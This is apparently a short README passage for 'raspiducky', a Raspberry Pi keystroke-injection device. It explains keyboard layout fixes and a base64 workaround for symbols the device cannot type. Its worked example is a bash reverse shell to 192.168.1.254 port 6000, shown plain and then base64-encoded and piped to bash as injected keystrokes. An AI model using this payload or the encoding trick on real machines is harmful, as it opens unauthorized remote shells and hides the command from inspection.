If you have problems when printing certain symbols try adjust your keyboard layout at:

      /etc/raspiducky/keyboard_layouts/current.py

Take a look to _hid-gadget-test.c_ for a list of available shortcuts.

Also, there is a workaround when a symbol can't be printed, just convert your string to base64, by example for run a reverse shell when you are unable to print **<** or **>** :

      bash -i >& /dev/tcp/192.168.1.254/6000 0>&1

You can:

      echo "bash -i >& /dev/tcp/192.168.1.254/6000 0>&1" | base64

And run that with raspiducky:

      STRING echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuMjU0LzYwMDAgMD4mMQo= | base64 --decode | bash